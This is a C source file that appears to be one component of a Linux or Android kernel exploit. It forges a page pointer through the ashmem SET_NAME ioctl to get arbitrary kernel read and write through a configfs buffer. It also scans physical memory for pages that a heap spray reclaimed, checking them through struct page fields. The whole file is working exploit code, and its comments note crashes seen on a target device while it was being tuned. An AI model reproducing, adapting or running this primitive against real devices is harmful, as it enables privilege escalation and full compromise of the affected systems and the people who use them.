/*
 * hvc_rw — configfs arb-rw fast primitive + owned-page scan.
 * Layer: primitive.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#include "common.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#include "hvc_rw.h"

/* hvc_forge: same idea as configfs_read_once's pfxes[] scan.  The read path
 * tries several SET_NAME copy bases at runtime, so it works even when
 * ASHMEM_NAME_PREFIX_LEN does not match this build.  Forge used to hardcode
 * 11 and therefore failed (EACCES/EINVAL) whenever the real base differed.
 * Env JER_PFX forces a specific value. */
static int hvc_forge_pfx(struct hvc_rw *h, uintptr_t blk, int pfx) {
  (void)pfx;
  /* strscpy(ashmem_area+11, user, 256) zero-pads after the NUL.  A 13-byte
   * string with the page pointer at offset 5 and NUL at 13 keeps the
   * configfs_buffer mutex (+0x20) and needs_read_fill (+0x40) zero. */
  unsigned char s[32];
  memset(s, 'A', sizeof(s));
  memcpy(s + 5, &blk, 8);
  s[13] = 0;
  if (ioctl(h->fd, ASHMEM_SET_NAME, s) != 0) return -1;
  h->blk = blk;
  return 0;
}

static int hvc_forge(struct hvc_rw *h, uintptr_t blk) {
  static const int pfxes[] = {0, 11, -11, 8, 16};
  const char *env = getenv("JER_PFX");
  if (env && *env) {
    if (hvc_forge_pfx(h, blk, atoi(env)) != 0) return -1;
    /* still verify: SET_NAME succeeding does not prove page landed */
    {
      unsigned char probe[16];
      memset(probe, 0, sizeof(probe));
      if (pread(h->fd, probe, sizeof(probe), 0) != (ssize_t)sizeof(probe)) {
        h->blk = (uintptr_t)~0ULL;
        return -1;
      }
    }
    return 0;
  }
  /* JER-PFXVERIFY: a SET_NAME ioctl can return 0 while the page pointer lands
   * in the wrong field (each prefix shifts the mapping).  configfs_read_once's
   * JER-PFXSCAN probes with pread right after SET_NAME; do the same here,
   * otherwise we pick the first ioctl-success prefix and every later pread
   * comes back ENOTTY. */
  for (size_t i = 0; i < sizeof(pfxes) / sizeof(pfxes[0]); i++) {
    if (hvc_forge_pfx(h, blk, pfxes[i]) != 0) continue;
    unsigned char probe[16];
    memset(probe, 0, sizeof(probe));
    if (pread(h->fd, probe, sizeof(probe), 0) == (ssize_t)sizeof(probe)) {
      return 0;
    }
    h->blk = (uintptr_t)~0ULL;
  }
  return -1;
}

/* Serialized against the legacy primitives via g_cfg_lock (util.c,
 * recursive): every read/write below takes it around the whole operation so
 * the cached block window cannot be forged away mid-sequence. */
void g_cfg_lock_enter(void);
void g_cfg_lock_leave(void);

/* JER-4K: configfs_read_iter only maps ONE page (buffer->page) and the
 * offset must stay inside it.  configfs_read_once uses
 *   page = target & ~0xfff,  pos = target & 0xfff
 * while this file used a 16 MB block, so pos could be megabytes past the
 * mapped page and pread would block or fault. */
#define HVC_PAGE_MASK 0xfffULL

int hvc_read64(struct hvc_rw *h, uintptr_t va, uint64_t *out) {
  uintptr_t blk = va;   /* JER-EXACTPAGE: configfs_read_once uses page=target (full) + pos=0 */
  int rc = -1;
  g_cfg_lock_enter();
  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pread(h->fd, out, 8, (off_t)0) == 8)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

int hvc_read_at(struct hvc_rw *h, uintptr_t va, void *out, size_t len) {
  uintptr_t blk = va;   /* JER-EXACTPAGE: configfs_read_once uses page=target (full) + pos=0 */
  int rc = -1;
  g_cfg_lock_enter();
  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pread(h->fd, out, len, (off_t)0) == (ssize_t)len)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

int hvc_write_at(struct hvc_rw *h, uintptr_t va, const void *data, size_t len) {
  uintptr_t blk = va;   /* JER-EXACTPAGE: configfs_read_once uses page=target (full) + pos=0 */
  int rc = -1;
  g_cfg_lock_enter();
  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pwrite(h->fd, data, len, (off_t)0) == (ssize_t)len)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

/* Locate order-3 blocks we GENUINELY own.  The reclaim sent the same 64KB
 * payload through the held socketpairs, so every captured frag page carries
 * the fake-fops table bytes at +0x180; the slots at +0x08/+0x10 were mutated
 * post-send on the captured page only, so the signature starts at +0x1a0.
 * Blocks whose skbs are still queued (never drained) are pinned ours for the
 * life of the relay -- unlike page_base+0x9350.. , whose read-back "verify"
 * passed while the pages were actually foreign (order3_hold_end released the
 * absorb pile): the vtn array tail got recycled and strlen(NULL) oopsed in
 * context_struct_to_string (hiview, pstore 337s).  Verify via struct page
 * (mm_types.h: mapping@0x08, _mapcount@0x18, _refcount@0x1c): OURS iff
 * refcount>=1 (buddy-freed => 0), mapcount==-1 (unmapped frag), mapping==0
 * (not slab/page-cache/anon).  Returns up to `want` 32KB-aligned VAs. */
extern uintptr_t phys_memstart;
extern uintptr_t vmemmap_runtime;
int resolve_vmemmap_base(int fd); /* vmemmap.c: from mem_section[]; called by
                                   * hvc3_find_owned.  Fails on WLZ: the
                                   * section-array roots are kmalloc'd (8B
                                   * align) but relaxing the page-align gate
                                   * accepted a bogus chunk -> wrong base ->
                                   * calibration fault.  Needs value-level
                                   * validation before adoption. */

static int hvc3_page_held(int fd, uintptr_t va) {
  /* the compile-time VMEMMAP_START constant is NOT valid on this kernel
   * (reading it oopsed copy_to_user at ffffffff03600000, pmd=0, pstore
   * 415s): use ONLY the runtime-discovered sparsemem base, and bound the
   * pfn to the 8 GB part so a wrong phys_memstart cannot escape it. */
  if (!vmemmap_runtime)
    return 0;
  uintptr_t pfn = (va - DIRECT_MAP_BASE + phys_memstart) >> 12;
  if (pfn >= 0x200000)
    return 0;
  uintptr_t page = vmemmap_runtime + pfn * STRUCT_PAGE_SIZE;
  /* v5.10 struct page: mapping@0x18, index@0x20, private@0x28,
   * _mapcount@0x30 (u32), _refcount@0x34 (u32).  The old 0x08/0x18/0x1c
   * offsets are the pre-5.10 layout and only ever matched by accident. */
  uint64_t mapping = kernel_read64(fd, page + STRUCT_SLAB_CACHE_OFF);
  uint64_t mr = kernel_read64(fd, page + STRUCT_PAGE_TYPE_OFF);
  uint32_t mapcount = (uint32_t)mr;
  uint32_t refcount = (uint32_t)(mr >> 32);
  return mapping == 0 && mapcount == 0xffffffffu && refcount >= 1 && refcount < 0x10000;
}

/* System RAM ranges from /proc/iomem: the configfs read is a plain
 * copy_to_user from the (already-mapped) linear VA, so a block that falls
 * in a hole between banks faults the kernel.  Scan may only touch phys
 * inside these ranges. */
#define IOMEM_MAX 32
static uintptr_t iomem_lo[IOMEM_MAX], iomem_hi[IOMEM_MAX];
static int iomem_cnt;

static void hvc3_iomem_init(void) {
  if (iomem_cnt)
    return;
  FILE *fp = fopen("/proc/iomem", "r");
  if (!fp)
    return;
  char line[256];
  while (fgets(line, sizeof(line), fp) && iomem_cnt < IOMEM_MAX) {
    if (!strstr(line, "System RAM"))
      continue;
    unsigned long long a, b;
    if (sscanf(line, "%llx - %llx", &a, &b) == 2) {
      iomem_lo[iomem_cnt] = (uintptr_t)a;
      iomem_hi[iomem_cnt] = (uintptr_t)b + 1;
      iomem_cnt++;
    }
  }
  fclose(fp);
}

static int hvc3_in_ram(uintptr_t phys) {
  if (!iomem_cnt)
    return 1; /* no table -> cannot filter; caller keeps other guards */
  for (int i = 0; i < iomem_cnt; i++)
    if (phys >= iomem_lo[i] && phys + 0x200000 <= iomem_hi[i])
      return 1;
  return 0;
}

int hvc3_find_owned(struct hvc_rw *h, uintptr_t page_base, uintptr_t out[4], int want) {
  static unsigned char sig[64];
  static unsigned char buf[0x200000];
  hvc3_iomem_init();
  if (!vmemmap_runtime)
    resolve_vmemmap_base(h->fd);
  /* calibrate: the order-3 block CONTAINING page_base is provably ours
   * (captured skb frag; test the head page -- tails carry no refcount).
   * If the held-test cannot see THAT, the vmemmap base is bogus -> trust
   * nothing, skip rename. */
  uintptr_t pb_head = page_base & ~0x7fffULL;
  if (!vmemmap_runtime || !hvc3_page_held(h->fd, pb_head)) {
    pr_warning("hvc3: vmemmap unverified (runtime=%016llx head=%016llx) "
               "-- no owned scan\n",
               (unsigned long long)vmemmap_runtime, (unsigned long long)pb_head);
    return 0;
  }
  if (hvc_read_at(h, page_base + 0x1a0, sig, 64) != 0)
    return 0;
  int found = 0;
  uintptr_t lo = (page_base > 0x2000000ULL) ? (page_base - 0x2000000ULL) : 0;
  lo &= ~0xffffffULL;
  uintptr_t hi = (page_base + 0x2000000ULL) & ~0xffffffULL;
  /* never read past the linear map of RAM (8 GB part): unmapped linear VA
   * would fault inside our own pwrite path */
  uintptr_t rend = DIRECT_MAP_BASE + 0x1f0000000ULL;
  if (hi > rend)
    hi = rend;
  for (uintptr_t blk = lo; blk <= hi && found < want; blk += 0x200000) {
    uintptr_t phys = blk - DIRECT_MAP_BASE + phys_memstart;
    if (!hvc3_in_ram(phys))
      continue; /* bank hole: copy_to_user would fault */
    if (hvc_read_at(h, blk, buf, sizeof(buf)) != 0)
      continue;
    for (uintptr_t off = 0; off + 0x1a0 + 64 <= sizeof(buf); off += 0x8000) {
      if (memcmp(buf + off + 0x1a0, sig, 64) != 0)
        continue;
      uintptr_t cand = blk + off;
      if (cand == page_base || (cand > page_base && cand - page_base < 0x10000))
        continue; /* keep block0 and its neighbor (stamp zone) intact */
      if (!hvc3_page_held(h->fd, cand))
        continue; /* signature survived but page is back on buddy */
      int dup = 0;
      for (int i = 0; i < found; i++) {
        if (out[i] == cand)
          dup = 1;
      }
      if (!dup) {
        out[found++] = cand;
        if (found >= want)
          break;
      }
    }
  }
  return found;
}